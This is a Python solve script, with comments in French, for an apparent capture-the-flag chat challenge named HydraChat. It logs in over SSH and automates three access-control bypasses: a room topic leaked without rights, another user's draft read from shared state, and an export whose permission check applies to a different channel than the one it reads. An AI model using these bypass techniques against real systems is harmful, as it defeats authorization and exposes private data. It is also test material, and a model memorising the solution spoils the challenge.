#!/usr/bin/env python3
"""HydraChat : récupère les trois morceaux du flag.

Usage : python3 solve.py <hôte> [port]
Bibliothèque standard + client OpenSSH. Compter jusqu'à ~90 s (cycle du bot de Kevin).

1. /join coffre        : le sujet du salon (morceau 1) s'affiche même sans droits.
2. rester dans #coffre : le brouillon de Kevin est dans la map partagée (morceau 2).
3. /export puis Tab    : les droits sont vérifiés sur #blabla, l'export lit #coffre (morceau 3).
"""
import os
import pty
import re
import select
import sys
import time

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = sys.argv[2] if len(sys.argv) > 2 else "2222"

pid, fd = pty.fork()
if pid == 0:
    os.execvp("ssh", [
        "ssh", "-tt", "-p", port,
        "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PubkeyAuthentication=no", "-o", "PreferredAuthentications=keyboard-interactive",
        "-o", "LogLevel=ERROR", f"joueur@{host}",
    ])

ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]|\x1b\][^\x07]*\x07|\x1b[()][A-Z0-9]|[\r\n]")


def segments(seconds):
    """Lit l'écran pendant `seconds` et renvoie les morceaux de texte affichés."""
    out, end = [], time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.05)
        if r:
            data = os.read(fd, 65536).decode(errors="replace")
            out += [s.strip(" │╭╮╰╯─") for s in ANSI.split(data)]
    return [s for s in out if s]


def send(keys):
    for k in keys:
        os.write(fd, k.encode())
        time.sleep(0.05)


segments(4)
send("z\x7f")
send("/join coffre\r")
screen = segments(2)
part1 = next(m.group(0) for s in screen if (m := re.search(r"IUTCTF\{\S*", s)))
print("morceau 1 :", part1)

part2, typing, changed, deadline = "", False, time.time(), time.time() + 120
while time.time() < deadline:
    for s in segments(0.5):
        if s.rstrip().endswith("c'est"):
            typing, part2, changed = True, "", time.time()
        elif typing and " " not in s and s.startswith(part2) and len(s) > len(part2) and "brouillon" not in s:
            part2, changed = s, time.time()
    if part2 and time.time() - changed > 3:
        break
print("morceau 2 :", part2)

send("/join blabla\r")
segments(1)
send("/export\r")
time.sleep(0.3)
send("\t")
screen = segments(4)
part3 = next(m.group(1) for s in screen if (m := re.search(r"sauvegarde du coffre : (\S+)", s)))
print("morceau 3 :", part3)

os.kill(pid, 9)
print(part1 + part2 + part3)
